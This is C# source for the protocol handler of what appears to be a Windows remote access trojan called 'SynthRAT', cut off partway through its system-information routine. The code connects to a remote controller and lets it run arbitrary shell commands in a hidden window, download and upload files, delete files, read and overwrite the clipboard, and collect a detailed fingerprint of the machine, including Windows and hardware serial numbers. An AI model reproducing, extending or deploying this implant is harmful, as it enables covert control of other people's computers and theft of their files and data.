// SynthRAT/windows/shared/Protocol.cs
using System;
using System.Collections.Generic;
using System.IO;
using System.IO.Compression;
using System.Linq;
using System.Management;
using System.Net.NetworkInformation;
using System.Net.Sockets;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;
using System.Threading.Tasks;
using Microsoft.Win32;

namespace SynthRAT
{
    public sealed class ProtocolClient : IDisposable
    {
        private readonly string _host;
        private readonly int _port;
        private TcpClient? _tcp;
        private StreamReader? _reader;
        private StreamWriter? _writer;
        private readonly object _writeLock = new();
        private volatile bool _running = true;

        // ── Persistent shell session ─────────────────────────────────────────
        private string _shellWorkingDir = "";

        // ── Upload state ─────────────────────────────────────────────────────
        private string? _pendingUploadPath;
        private long _pendingUploadSize = 0;
        private MemoryStream? _pendingUploadData;

        // ── Win32 clipboard P/Invoke ─────────────────────────────────────
        [DllImport("user32.dll", SetLastError = true)]
        private static extern bool OpenClipboard(IntPtr hWndNewOwner);
        [DllImport("user32.dll", SetLastError = true)]
        private static extern bool CloseClipboard();
        [DllImport("user32.dll", SetLastError = true)]
        private static extern bool EmptyClipboard();
        [DllImport("user32.dll", SetLastError = true)]
        private static extern IntPtr GetClipboardData(uint uFormat);
        [DllImport("user32.dll", SetLastError = true)]
        private static extern IntPtr SetClipboardData(uint uFormat, IntPtr hMem);
        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern IntPtr GlobalAlloc(uint uFlags, UIntPtr dwBytes);
        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern IntPtr GlobalLock(IntPtr hMem);
        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool GlobalUnlock(IntPtr hMem);
        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern IntPtr GlobalFree(IntPtr hMem);
        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool GetFirmwareType(out int firmwareType);

        private const uint CF_UNICODETEXT = 13;
        private const uint GMEM_MOVEABLE = 0x0002;

        public ProtocolClient(string host, int port) { _host = host; _port = port; }

        public async Task ConnectAsync(CancellationToken ct)
        {
            _tcp = new TcpClient { NoDelay = true };
            await _tcp.ConnectAsync(_host, _port, ct);
            var stream = _tcp.GetStream();
            _reader = new StreamReader(stream, new UTF8Encoding(false), false, 65536);
            _writer = new StreamWriter(stream, new UTF8Encoding(false), 65536) { AutoFlush = true, NewLine = "\n" };
        }

        public async Task RunAsync(CancellationToken ct)
        {
            while (_running && !ct.IsCancellationRequested)
            {
                string? line;
                try { line = await _reader!.ReadLineAsync(ct); }
                catch { break; }
                if (line == null) break;

                var trimmed = line.Trim();

                // ── File upload chunks (handled before DispatchAsync) ────
                if (trimmed.StartsWith("FILE_UPLOAD|DATA|"))
                {
                    try
                    {
                        _pendingUploadData ??= new MemoryStream();
                        var b64 = trimmed.Substring("FILE_UPLOAD|DATA|".Length);
                        var bytes = Convert.FromBase64String(b64);
                        _pendingUploadData.Write(bytes, 0, bytes.Length);
                        await SendAsync($"FILE_UPLOAD|ACK|{_pendingUploadData.Length}");
                    }
                    catch (Exception e)
                    {
                        await SendAsync($"FILE_OP|{{\"success\":false,\"error\":\"chunk error: {Escape(e.Message)}\"}}");
                    }
                    continue;
                }

                if (trimmed == "FILE_UPLOAD|END")
                {
                    try
                    {
                        if (_pendingUploadData != null && !string.IsNullOrEmpty(_pendingUploadPath))
                        {
                            var dir = Path.GetDirectoryName(_pendingUploadPath);
                            if (!string.IsNullOrEmpty(dir) && !Directory.Exists(dir))
                                Directory.CreateDirectory(dir);
                            File.WriteAllBytes(_pendingUploadPath, _pendingUploadData.ToArray());
                            await SendAsync($"FILE_OP|{{\"success\":true,\"written\":{_pendingUploadData.Length}}}");
                        }
                        else
                        {
                            await SendAsync("FILE_OP|{\"success\":false,\"error\":\"no upload in progress\"}");
                        }
                    }
                    catch (Exception e)
                    {
                        await SendAsync($"FILE_OP|{{\"success\":false,\"error\":\"write error: {Escape(e.Message)}\"}}");
                    }
                    finally
                    {
                        _pendingUploadData?.Dispose();
                        _pendingUploadData = null;
                        _pendingUploadPath = null;
                        _pendingUploadSize = 0;
                    }
                    continue;
                }

                try { await DispatchAsync(trimmed); }
                catch (Exception ex) { await SendAsync("ERR|" + Escape(ex.Message)); }
            }
        }

        private async Task DispatchAsync(string line)
        {
            string cmd, args;
            if (line.StartsWith("{"))
            {
                try
                {
                    using var doc = System.Text.Json.JsonDocument.Parse(line);
                    cmd  = doc.RootElement.TryGetProperty("command", out var c) ? (c.GetString() ?? "").ToLowerInvariant() : "";
                    args = doc.RootElement.TryGetProperty("args", out var a) ? (a.GetString() ?? "") : "";
                }
                catch { (cmd, args) = SplitPipe(line); }
            }
            else { (cmd, args) = SplitPipe(line); }

            switch (cmd)
            {
                case "ping":            await SendAsync("PONG"); break;
                case "info":
                case "device_info":     await SendAsync("INFO|" + InfoJson()); break;
                case "storage_info":    await SendAsync("STORAGE_INFO|" + StorageInfoJson()); break;

                // ── File listing / read / write ──────────────────────────
                case "files_list":
                case "list_files":      await SendAsync("FILES|" + ListFiles(args)); break;
                case "file_get":
                case "download":        await SendFileAsync(args); break;

                // ── File operations ──────────────────────────────────────
                case "file_delete":
                case "delete":          await SendAsync("FILE_OP|" + DeletePath(args)); break;
                case "file_mkdir":
                case "mkdir":           await SendAsync("FILE_OP|" + MakeDir(args)); break;
                case "file_rename":
                case "rename":          await SendAsync("FILE_OP|" + RenamePath(args)); break;
                case "file_copy":
                case "copy":            await SendAsync("FILE_OP|" + CopyPath(args)); break;
                case "file_move":
                case "move":            await SendAsync("FILE_OP|" + MovePath(args)); break;
                case "file_zip":
                case "zip":             await SendAsync("FILE_OP|" + ZipPath(args)); break;
                case "file_unzip":
                case "unzip":           await SendAsync("FILE_OP|" + UnzipPath(args)); break;
                case "file_info":       await SendAsync("FILE_OP|" + FileInfo(args)); break;
                case "file_search":     await SendAsync("FILE_OP|" + SearchFiles(args)); break;
                case "file_exists":     await SendAsync("FILE_OP|" + FileExists(args)); break;

                // ── File upload ──────────────────────────────────────────
                case "file_upload":
                case "upload":          await PrepareUploadAsync(args); break;

                // ── Clipboard ────────────────────────────────────────────
                case "clipboard_get":   await SendAsync("CLIPBOARD_GET|" + ClipboardGet()); break;
                case "clipboard_set":   await SendAsync("CLIPBOARD_SET|" + ClipboardSet(args)); break;

                // ── Shell ────────────────────────────────────────────────
                case "shell":
                case "exec":            await HandleShellAsync(args); break;
                case "shell_kill":      ShellKill(); await SendAsync("SHELL_KILLED|{\"success\":true}"); break;
                case "shell_cd":        await HandleShellAsync($"cd /d \"{args}\""); break;

                default:                await SendAsync("UNKNOWN_CMD|" + cmd); break;
            }
        }

        private static (string, string) SplitPipe(string line)
        {
            var idx = line.IndexOf('|');
            return idx < 0
                ? (line.Trim().ToLowerInvariant(), "")
                : (line.Substring(0, idx).Trim().ToLowerInvariant(), line.Substring(idx + 1));
        }

        public Task SendAsync(string line)
        {
            lock (_writeLock) { try { _writer!.WriteLine(line); } catch { } }
            return Task.CompletedTask;
        }

        // ═══════════════════════════════════════════════════════════════════════
        //  FILE SEND (download from payload)
        // ═══════════════════════════════════════════════════════════════════════

        private async Task SendFileAsync(string path)
        {
            try
            {
                if (!File.Exists(path)) { await SendAsync("FILE_GET|{\"success\":false,\"error\":\"not found\"}"); return; }
                var bytes = await File.ReadAllBytesAsync(path);
                var name = Path.GetFileName(path);
                await SendAsync($"FILE_CHUNK|START|{name}|{bytes.Length}");
                const int chunk = 32_768;
                for (int i = 0; i < bytes.Length; i += chunk)
                {
                    var slice = bytes.AsSpan(i, Math.Min(chunk, bytes.Length - i)).ToArray();
                    await SendAsync("FILE_CHUNK|DATA|" + Convert.ToBase64String(slice));
                    await Task.Delay(5);
                }
                await SendAsync("FILE_CHUNK|END");
            }
            catch (Exception e) { await SendAsync($"FILE_GET|{{\"success\":false,\"error\":\"{Escape(e.Message)}\"}}"); }
        }

        // ═══════════════════════════════════════════════════════════════════════
        //  FILE OPERATIONS
        // ═══════════════════════════════════════════════════════════════════════

        private static string MakeDir(string args)
        {
            try
            {
                var dir = Path.GetFullPath(args.Trim().Trim('"'));
                if (Directory.Exists(dir)) return "{\"success\":false,\"error\":\"already exists\"}";
                Directory.CreateDirectory(dir);
                return "{\"success\":true}";
            }
            catch (Exception e) { return $"{{\"success\":false,\"error\":\"{Escape(e.Message)}\"}}"; }
        }

        private static string RenamePath(string args)
        {
            try
            {
                var parts = args.Split('|', 2);
                if (parts.Length < 2) return "{\"success\":false,\"error\":\"invalid format. Use: src|dst\"}";
                var src = Path.GetFullPath(parts[0].Trim().Trim('"'));
                var dst = Path.GetFullPath(parts[1].Trim().Trim('"'));
                if (File.Exists(src)) { File.Move(src, dst); return "{\"success\":true}"; }
                if (Directory.Exists(src)) { Directory.Move(src, dst); return "{\"success\":true}"; }
                return "{\"success\":false,\"error\":\"source not found\"}";
            }
            catch (Exception e) { return $"{{\"success\":false,\"error\":\"{Escape(e.Message)}\"}}"; }
        }

        private static string CopyPath(string args)
        {
            try
            {
                var parts = args.Split('|', 2);
                if (parts.Length < 2) return "{\"success\":false,\"error\":\"invalid format. Use: src|dst\"}";
                var src = Path.GetFullPath(parts[0].Trim().Trim('"'));
                var dst = Path.GetFullPath(parts[1].Trim().Trim('"'));
                if (Directory.Exists(src)) { CopyDirectory(src, dst); return "{\"success\":true}"; }
                if (File.Exists(src)) { File.Copy(src, dst, true); return "{\"success\":true}"; }
                return "{\"success\":false,\"error\":\"source not found\"}";
            }
            catch (Exception e) { return $"{{\"success\":false,\"error\":\"{Escape(e.Message)}\"}}"; }
        }

        private static string MovePath(string args) => RenamePath(args);

        private static void CopyDirectory(string src, string dst)
        {
            Directory.CreateDirectory(dst);
            foreach (var file in Directory.GetFiles(src))
            {
                var target = Path.Combine(dst, Path.GetFileName(file));
                File.Copy(file, target, true);
            }
            foreach (var dir in Directory.GetDirectories(src))
            {
                var target = Path.Combine(dst, Path.GetFileName(dir));
                CopyDirectory(dir, target);
            }
        }

        private static string DeletePath(string args)
        {
            try
            {
                var path = Path.GetFullPath(args.Trim().Trim('"'));
                if (File.Exists(path)) { File.Delete(path); return "{\"success\":true}"; }
                if (Directory.Exists(path)) { Directory.Delete(path, true); return "{\"success\":true}"; }
                return "{\"success\":false,\"error\":\"not found\"}";
            }
            catch (Exception e) { return $"{{\"success\":false,\"error\":\"{Escape(e.Message)}\"}}"; }
        }

        private static string ZipPath(string args)
        {
            try
            {
                // args = "path_to_zip|zip_file_path"
                var parts = args.Split('|', 2);
                if (parts.Length < 2) return "{\"success\":false,\"error\":\"invalid format. Use: target|zip_path\"}";
                var target = Path.GetFullPath(parts[0].Trim().Trim('"'));
                var zipPath = Path.GetFullPath(parts[1].Trim().Trim('"'));
                if (!Directory.Exists(target) && !File.Exists(target))
                    return "{\"success\":false,\"error\":\"target not found\"}";

                if (File.Exists(zipPath)) File.Delete(zipPath);

                if (Directory.Exists(target))
                {
                    ZipFile.CreateFromDirectory(target, zipPath, CompressionLevel.Optimal, includeBaseDirectory: false);
                }
                else
                {
                    // Zip a single file
                    using var archive = ZipFile.Open(zipPath, ZipArchiveMode.Create);
                    archive.CreateEntryFromFile(target, Path.GetFileName(target));
                }
                return "{\"success\":true}";
            }
            catch (Exception e) { return $"{{\"success\":false,\"error\":\"{Escape(e.Message)}\"}}"; }
        }

        private static string UnzipPath(string args)
        {
            try
            {
                // args = "zip_file|extract_to_dir"
                var parts = args.Split('|', 2);
                if (parts.Length < 2) return "{\"success\":false,\"error\":\"invalid format. Use: zip_path|dest_dir\"}";
                var zipPath = Path.GetFullPath(parts[0].Trim().Trim('"'));
                var dst = Path.GetFullPath(parts[1].Trim().Trim('"'));
                if (!File.Exists(zipPath)) return "{\"success\":false,\"error\":\"zip not found\"}";
                Directory.CreateDirectory(dst);
                ZipFile.ExtractToDirectory(zipPath, dst, overwriteFiles: true);
                return "{\"success\":true}";
            }
            catch (Exception e) { return $"{{\"success\":false,\"error\":\"{Escape(e.Message)}\"}}"; }
        }

        private static string FileInfo(string args)
        {
            try
            {
                var path = Path.GetFullPath(args.Trim().Trim('"'));
                if (File.Exists(path))
                {
                    var fi = new FileInfo(path);
                    var sb = new StringBuilder();
                    sb.Append('{');
                    sb.Append($"\"success\":true,\"type\":\"file\",");
                    sb.Append($"\"name\":\"{Escape(fi.Name)}\",");
                    sb.Append($"\"path\":\"{Escape(fi.FullName)}\",");
                    sb.Append($"\"size\":{fi.Length},");
                    sb.Append($"\"created\":\"{fi.CreationTime:o}\",");
                    sb.Append($"\"modified\":\"{fi.LastWriteTime:o}\",");
                    sb.Append($"\"accessed\":\"{fi.LastAccessTime:o}\",");
                    sb.Append($"\"extension\":\"{Escape(fi.Extension)}\",");
                    sb.Append($"\"is_read_only\":{(fi.IsReadOnly ? "true" : "false")},");
                    sb.Append($"\"is_hidden\":{((fi.Attributes & FileAttributes.Hidden) != 0 ? "true" : "false")},");
                    sb.Append($"\"attributes\":\"{Escape(fi.Attributes.ToString())}\"");
                    sb.Append('}');
                    return sb.ToString();
                }
                if (Directory.Exists(path))
                {
                    var di = new DirectoryInfo(path);
                    var sb = new StringBuilder();
                    sb.Append('{');
                    sb.Append($"\"success\":true,\"type\":\"dir\",");
                    sb.Append($"\"name\":\"{Escape(di.Name)}\",");
                    sb.Append($"\"path\":\"{Escape(di.FullName)}\",");
                    sb.Append($"\"file_count\":{di.GetFiles().Length},");
                    sb.Append($"\"dir_count\":{di.GetDirectories().Length},");
                    sb.Append($"\"created\":\"{di.CreationTime:o}\",");
                    sb.Append($"\"modified\":\"{di.LastWriteTime:o}\",");
                    sb.Append($"\"attributes\":\"{Escape(di.Attributes.ToString())}\"");
                    sb.Append('}');
                    return sb.ToString();
                }
                return "{\"success\":false,\"error\":\"not found\"}";
            }
            catch (Exception e) { return $"{{\"success\":false,\"error\":\"{Escape(e.Message)}\"}}"; }
        }

        private static string SearchFiles(string args)
        {
            try
            {
                // args = "path|pattern"
                var parts = args.Split('|', 2);
                if (parts.Length < 2) return "{\"success\":false,\"error\":\"invalid format. Use: path|pattern\"}";
                var root = Path.GetFullPath(parts[0].Trim().Trim('"'));
                var pattern = parts[1].Trim();
                if (!Directory.Exists(root)) return "{\"success\":false,\"error\":\"root not found\"}";

                var results = new List<string>();
                try
                {
                    foreach (var f in Directory.EnumerateFiles(root, pattern, SearchOption.AllDirectories).Take(200))
                        results.Add(f);
                    foreach (var d in Directory.EnumerateDirectories(root, pattern, SearchOption.AllDirectories).Take(200))
                        results.Add(d);
                }
                catch { }

                var sb = new StringBuilder();
                sb.Append("{\"success\":true,\"entries\":[");
                bool first = true;
                foreach (var p in results.Take(200))
                {
                    if (!first) sb.Append(',');
                    first = false;
                    bool isDir = Directory.Exists(p);
                    long size = isDir ? 0 : new FileInfo(p).Length;
                    sb.Append($"{{\"name\":\"{Escape(Path.GetFileName(p))}\",\"path\":\"{Escape(p)}\",\"dir\":{(isDir ? "true" : "false")},\"size\":{size}}}");
                }
                sb.Append("]}");
                return sb.ToString();
            }
            catch (Exception e) { return $"{{\"success\":false,\"error\":\"{Escape(e.Message)}\"}}"; }
        }

        private static string FileExists(string args)
        {
            var path = Path.GetFullPath(args.Trim().Trim('"'));
            return $"{{\"success\":true,\"exists\":{(File.Exists(path) || Directory.Exists(path) ? "true" : "false")}}}";
        }

        // ── Upload preparation ───────────────────────────────────────────
        // Client sends: file_upload|<path>|<size>
        // Then: FILE_UPLOAD|DATA|<base64>  (multiple)
        // Then: FILE_UPLOAD|END
        // RunAsync intercepts the DATA/END lines.

        private async Task PrepareUploadAsync(string args)
        {
            try
            {
                var parts = args.Split('|', 2);
                if (parts.Length < 2)
                {
                    await SendAsync("FILE_OP|{\"success\":false,\"error\":\"invalid format. Use: path|size\"}");
                    return;
                }
                var path = Path.GetFullPath(parts[0].Trim().Trim('"'));
                var size = long.TryParse(parts[1], out var s) ? s : 0;

                _pendingUploadPath = path;
                _pendingUploadSize = size;
                _pendingUploadData?.Dispose();
                _pendingUploadData = new MemoryStream();

                await SendAsync("FILE_OP|{\"success\":true,\"message\":\"ready for data\"}");
            }
            catch (Exception e)
            {
                await SendAsync($"FILE_OP|{{\"success\":false,\"error\":\"{Escape(e.Message)}\"}}");
            }
        }

        // ═══════════════════════════════════════════════════════════════════════
        //  SHELL — per-command cmd /C (no persistent shell)
        // ═══════════════════════════════════════════════════════════════════════

        private async Task HandleShellAsync(string command)
        {
            if (string.IsNullOrWhiteSpace(command))
            {
                await SendAsync("SHELL|{\"success\":false,\"error\":\"empty command\"}");
                return;
            }

            try
            {
                var cmd = command.Trim();

                // ── Built-in: cd ──────────────────────────────────────────
                if (cmd.StartsWith("cd", StringComparison.OrdinalIgnoreCase) &&
                    cmd.Length > 2 &&
                    (char.IsWhiteSpace(cmd[2]) || cmd[2] == '.' || cmd[2] == '/'))
                {
                    var target = cmd.Substring(2).Trim().Trim('"');
                    if (target.StartsWith("/d ", StringComparison.OrdinalIgnoreCase))
                        target = target.Substring(3).Trim().Trim('"');

                    var current = string.IsNullOrEmpty(_shellWorkingDir)
                        ? Environment.GetFolderPath(Environment.SpecialFolder.UserProfile)
                        : _shellWorkingDir;

                    string newDir;
                    if (Path.IsPathRooted(target))
                        newDir = target;
                    else
                        newDir = Path.GetFullPath(Path.Combine(current, target));

                    if (Directory.Exists(newDir))
                    {
                        _shellWorkingDir = newDir;
                        await SendAsync($"SHELL|{{\"success\":true,\"output\":\"\",\"cwd\":\"{Escape(_shellWorkingDir)}\"}}");
                    }
                    else
                    {
                        await SendAsync($"SHELL|{{\"success\":false,\"error\":\"Directory not found: {Escape(target)}\"}}");
                    }
                    return;
                }

                // ── All other commands: cmd /C <cmd> ──────────────────────
                var workingDir = string.IsNullOrEmpty(_shellWorkingDir)
                    ? Environment.GetFolderPath(Environment.SpecialFolder.UserProfile)
                    : _shellWorkingDir;

                var psi = new System.Diagnostics.ProcessStartInfo
                {
                    FileName = "cmd.exe",
                    Arguments = "/C " + cmd,
                    WorkingDirectory = workingDir,
                    RedirectStandardOutput = true,
                    RedirectStandardError = true,
                    UseShellExecute = false,
                    CreateNoWindow = true,
                    StandardOutputEncoding = Encoding.UTF8,
                    StandardErrorEncoding = Encoding.UTF8,
                };

                using var p = System.Diagnostics.Process.Start(psi)
                    ?? throw new Exception("Failed to start cmd.exe");

                var output = new StringBuilder();
                var errOutput = new StringBuilder();

                var outTask = Task.Run(() =>
                {
                    string? line;
                    while ((line = p.StandardOutput.ReadLine()) != null)
                        output.AppendLine(line);
                });
                var errTask = Task.Run(() =>
                {
                    string? line;
                    while ((line = p.StandardError.ReadLine()) != null)
                        errOutput.AppendLine(line);
                });

                var all = Task.WhenAll(outTask, errTask);
                var finished = await Task.WhenAny(all, Task.Delay(30_000));

                if (finished != all)
                {
                    try { p.Kill(true); } catch { }
                    output.AppendLine("[command timed out after 30s]");
                }

                var combined = output.ToString();
                if (errOutput.Length > 0) combined += errOutput.ToString();
                if (combined.EndsWith("\r\n")) combined = combined[..^2];
                else if (combined.EndsWith("\n")) combined = combined[..^1];

                await SendAsync(
                    $"SHELL|{{\"success\":true,\"output\":\"{Escape(combined)}\",\"cwd\":\"{Escape(_shellWorkingDir)}\"}}");
            }
            catch (Exception e)
            {
                await SendAsync($"SHELL|{{\"success\":false,\"error\":\"{Escape(e.Message)}\"}}");
            }
        }

        private void ShellKill()
        {
            _shellWorkingDir = "";
        }

        private static string Escape(string s) =>
            s.Replace("\\", "\\\\").Replace("\"", "\\\"").Replace("\r", "").Replace("\n", "\\n");

        // ═══════════════════════════════════════════════════════════════════
        //  ENRICHED InfoJson — static + WMI data
        // ═══════════════════════════════════════════════════════════════════

        private static string InfoJson()
        {
            var sb = new StringBuilder();
            sb.Append('{');

            var os = Environment.OSVersion;
            var sysDrive = Path.GetPathRoot(Environment.SystemDirectory) ?? "C:\\";
            long totalRamBytes = 0;
            try { totalRamBytes = GC.GetGCMemoryInfo().TotalAvailableMemoryBytes; } catch { }
            long uptimeSec = 0;
            try { uptimeSec = Environment.TickCount64 / 1000; } catch { }
            long nowEpoch = DateTimeOffset.Now.ToUnixTimeSeconds();

            // ── Basic system ─────────────────────────────────────────────
            sb.Append("\"success\":true,");
            sb.Append($"\"platform\":\"windows\",");
            sb.Append($"\"hostname\":\"{Escape(Environment.MachineName)}\",");
            sb.Append($"\"user\":\"{Escape(Environment.UserName)}\",");
            sb.Append($"\"domain\":\"{Escape(Environment.UserDomainName ?? "")}\",");
            sb.Append($"\"os\":\"{Escape(os.VersionString)}\",");
            sb.Append($"\"os_version\":\"{Escape(os.Version.ToString())}\",");
            sb.Append($"\"os_platform\":\"{Escape(os.Platform.ToString())}\",");
            sb.Append($"\"os_full\":\"{Escape(RuntimeInformation.OSDescription)}\",");
            sb.Append($"\"arch\":\"{Escape(RuntimeInformation.OSArchitecture.ToString())}\",");
            sb.Append($"\"process_arch\":\"{Escape(RuntimeInformation.ProcessArchitecture.ToString())}\",");
            sb.Append($"\"processor_count\":{Environment.ProcessorCount},");
            sb.Append($"\"user_interactive\":{(Environment.UserInteractive ? "true" : "false")},");
            sb.Append($"\"total_ram_bytes\":{totalRamBytes},");
            sb.Append($"\"uptime_seconds\":{uptimeSec},");
            sb.Append($"\"boot_time_epoch\":{nowEpoch - uptimeSec},");
            sb.Append($"\"now_epoch\":{nowEpoch},");
            sb.Append($"\"timezone\":\"{Escape(TimeZoneInfo.Local.DisplayName)}\",");
            sb.Append($"\"timezone_id\":\"{Escape(TimeZoneInfo.Local.Id)}\",");
            sb.Append($"\"utc_offset_minutes\":{(int)TimeZoneInfo.Local.GetUtcOffset(DateTime.Now).TotalMinutes},");
            sb.Append($"\"culture\":\"{Escape(System.Globalization.CultureInfo.CurrentCulture.Name)}\",");
            sb.Append($"\"ui_culture\":\"{Escape(System.Globalization.CultureInfo.CurrentUICulture.Name)}\",");

            // ── Environment / paths ─────────────────────────────────────
            sb.Append("\"env\":{");
            sb.Append($"\"system_dir\":\"{Escape(Environment.SystemDirectory)}\",");
            sb.Append($"\"windows_dir\":\"{Escape(Environment.GetFolderPath(Environment.SpecialFolder.Windows))}\",");
            sb.Append($"\"program_files\":\"{Escape(Environment.GetFolderPath(Environment.SpecialFolder.ProgramFiles))}\",");
            sb.Append($"\"user_profile\":\"{Escape(Environment.GetFolderPath(Environment.SpecialFolder.UserProfile))}\",");
            sb.Append($"\"temp\":\"{Escape(Path.GetTempPath())}\",");
            sb.Append($"\"path_length\":{Environment.GetEnvironmentVariable("PATH")?.Length ?? 0},");
            sb.Append($"\"clr_version\":\"{Escape(Environment.Version.ToString())}\",");
            sb.Append($"\"command_line\":\"{Escape(Environment.CommandLine)}\"");
            sb.Append("},");

            // ── System identity via WMI ──────────────────────────────────
            foreach (var o in WmiQuery("SELECT UUID, Vendor, Name FROM Win32_ComputerSystemProduct"))
            {
                sb.Append($"\"system_uuid\":\"{Escape(SafeStr(o["UUID"]))}\",");
                sb.Append($"\"system_vendor\":\"{Escape(SafeStr(o["Vendor"]))}\",");
                sb.Append($"\"system_product_name\":\"{Escape(SafeStr(o["Name"]))}\",");
                break;
            }

            foreach (var o in WmiQuery("SELECT Caption, BuildNumber, InstallDate, RegisteredUser, SerialNumber FROM Win32_OperatingSystem"))
            {
                sb.Append($"\"windows_edition\":\"{Escape(SafeStr(o["Caption"]))}\",");
                sb.Append($"\"windows_build\":\"{Escape(SafeStr(o["BuildNumber"]))}\",");
                var installDate = SafeStr(o["InstallDate"]);
                var installDateHuman = "";
                try
                {
                    if (installDate.Length >= 8)
                        installDateHuman = $"{installDate.Substring(0, 4)}-{installDate.Substring(4, 2)}-{installDate.Substring(6, 2)}";
                }
                catch { }
                sb.Append($"\"windows_install_date\":\"{Escape(installDateHuman)}\",");
                sb.Append($"\"registered_user\":\"{Escape(SafeStr(o["RegisteredUser"]))}\",");
                sb.Append($"\"windows_serial\":\"{Escape(SafeStr(o["SerialNumber"]))}\",");
                break;
            }

            // Activation
            sb.Append("\"activation\":[");
            {
                bool first = true;
                foreach (var o in WmiQuery(
                    "SELECT Name, Description, LicenseStatus FROM SoftwareLicensingProduct WHERE PartialProductKey IS NOT NULL AND ApplicationId = '55c92734-d682-4d71-983e-d6ec3f16059f'"))
                {
                    if (!first) sb.Append(',');
                    first = false;
                    int status = SafeInt(o["LicenseStatus"]);
                    string statusStr = status switch
                    {
                        0 => "Unlicensed",
                        1 => "Licensed",
                        2 => "OOBGrace",
                        3 => "OOTGrace",
                        4 => "NonGenuineGrace",
                        5 => "Notification",
                        6 => "ExtendedGrace",
                        _ => "Unknown"
                    };
                    sb.Append('{');
                    sb.Append($"\"name\":\"{Escape(SafeStr(o["Name"]))}\",");
                    sb.Append($"\"status_code\":{status},");
                    sb.Append($"\"status\":\"{Escape(statusStr)}\"");
                    sb.Append('}');
                }
            }
            sb.Append("],");

            // Workgroup / domain
            foreach (var o in WmiQuery("SELECT PartOfDomain, Domain, Workgroup FROM Win32_ComputerSystem"))
            {
                sb.Append($"\"part_of_domain\":{(SafeBool(o["PartOfDomain"]) ? "true" : "false")},");
                sb.Append($"\"workgroup\":\"{Escape(SafeStr(o["Workgroup"]))}\",");
                break;
            }

            // ── CPUs ─────────────────────────────────────────────────────
            sb.Append("\"cpus\":[");
            {
                bool first = true;
                foreach (var cpu in WmiQuery(
                    "SELECT Name, Manufacturer, MaxClockSpeed, NumberOfCores, NumberOfLogicalProcessors, L2CacheSize, L3CacheSize, Architecture, SocketDesignation, CurrentClockSpeed, VirtualizationFirmwareEnabled, SecondLevelAddressTranslationExtensions FROM Win32_Processor"))
                {
                    if (!first) sb.Append(',');
                    first = false;
                    sb.Append('{');
                    sb.Append($"\"name\":\"{Escape(SafeStr(cpu["Name"]))}\",");
                    sb.Append($"\"manufacturer\":\"{Escape(SafeStr(cpu["Manufacturer"]))}\",");
                    sb.Append($"\"max_clock_mhz\":{SafeInt(cpu["MaxClockSpeed"])},");
                    sb.Append($"\"current_clock_mhz\":{SafeInt(cpu["CurrentClockSpeed"])},");
                    sb.Append($"\"cores\":{SafeInt(cpu["NumberOfCores"])},");
                    sb.Append($"\"logical_processors\":{SafeInt(cpu["NumberOfLogicalProcessors"])},");
                    sb.Append($"\"l2_cache_kb\":{SafeInt(cpu["L2CacheSize"])},");
                    sb.Append($"\"l3_cache_kb\":{SafeInt(cpu["L3CacheSize"])},");
                    sb.Append($"\"architecture\":{SafeInt(cpu["Architecture"])},");
                    sb.Append($"\"socket\":\"{Escape(SafeStr(cpu["SocketDesignation"]))}\",");
                    sb.Append($"\"virtualization_enabled\":{(SafeBool(cpu["VirtualizationFirmwareEnabled"]) ? "true" : "false")},");
                    sb.Append($"\"slat\":{(SafeBool(cpu["SecondLevelAddressTranslationExtensions"]) ? "true" : "false")}");
                    sb.Append('}');
                }
            }
            sb.Append("],");

            // ── RAM modules ──────────────────────────────────────────────
            sb.Append("\"memory_modules\":[");
            {
                bool first = true;
                foreach (var m in WmiQuery(
                    "SELECT Capacity, Speed, Manufacturer, PartNumber, SerialNumber, DeviceLocator, MemoryType, FormFactor, SMBIOSMemoryType FROM Win32_PhysicalMemory"))
                {
                    if (!first) sb.Append(',');
                    first = false;
                    sb.Append('{');
                    sb.Append($"\"capacity_bytes\":{SafeLong(m["Capacity"])},");
                    sb.Append($"\"speed_mhz\":{SafeInt(m["Speed"])},");
                    sb.Append($"\"manufacturer\":\"{Escape(SafeStr(m["Manufacturer"]))}\",");
                    sb.Append($"\"part_number\":\"{Escape(SafeStr(m["PartNumber"]).Trim())}\",");
                    sb.Append($"\"serial\":\"{Escape(SafeStr(m["SerialNumber"]))}\",");
                    sb.Append($"\"slot\":\"{Escape(SafeStr(m["DeviceLocator"]))}\",");
                    sb.Append($"\"memory_type\":{SafeInt(m["MemoryType"])},");
                    sb.Append($"\"smbios_memory_type\":{SafeInt(m["SMBIOSMemoryType"])},");
                    sb.Append($"\"form_factor\":{SafeInt(m["FormFactor"])}");
                    sb.Append('}');
                }
            }
            sb.Append("],");

            // ── Page file ────────────────────────────────────────────────
            sb.Append("\"page_file\":{");
            foreach (var p in WmiQuery("SELECT AllocatedBaseSize, CurrentUsage, PeakUsage FROM Win32_PageFileUsage"))
            {
                sb.Append($"\"allocated_mb\":{SafeInt(p["AllocatedBaseSize"])},");
                sb.Append($"\"current_usage_mb\":{SafeInt(p["CurrentUsage"])},");
                sb.Append($"\"peak_usage_mb\":{SafeInt(p["PeakUsage"])}");
                break;
            }
            sb.Append("},");

            // ── Disks ────────────────────────────────────────────────────
            sb.Append("\"disks\":[");
            try
            {
                bool first = true;
                foreach (var d in DriveInfo.GetDrives())
                {
                    try
                    {
                        if (!d.IsReady) continue;
                        if (!first) sb.Append(',');
                        first = false;

                        string diskType = "Unknown";
                        string diskModel = "";
                        string diskSerial = "";
                        foreach (var pd in WmiQuery(
                            "SELECT FriendlyName, MediaType, BusType, SerialNumber FROM MSFT_PhysicalDisk",
                            "root\\Microsoft\\Windows\\Storage"))
                        {
                            int mt = SafeInt(pd["MediaType"]);
                            int bt = SafeInt(pd["BusType"]);
                            diskType = mt switch
                            {
                                3 => "HDD",
                                4 => "SSD",
                                5 => "SCM",
                                _ => bt switch { 17 => "NVMe", 11 => "SATA", 8 => "USB", _ => "Unknown" }
                            };
                            diskModel = SafeStr(pd["FriendlyName"]);
                            diskSerial = SafeStr(pd["SerialNumber"]);
                            break;
                        }

                        sb.Append('{');
                        sb.Append($"\"name\":\"{Escape(d.Name)}\",");
                        sb.Append($"\"label\":\"{Escape(d.VolumeLabel)}\",");
                        sb.Append($"\"format\":\"{Escape(d.DriveFormat)}\",");
                        sb.Append($"\"type\":\"{Escape(d.DriveType.ToString())}\",");
                        sb.Append($"\"media_type\":\"{Escape(diskType)}\",");
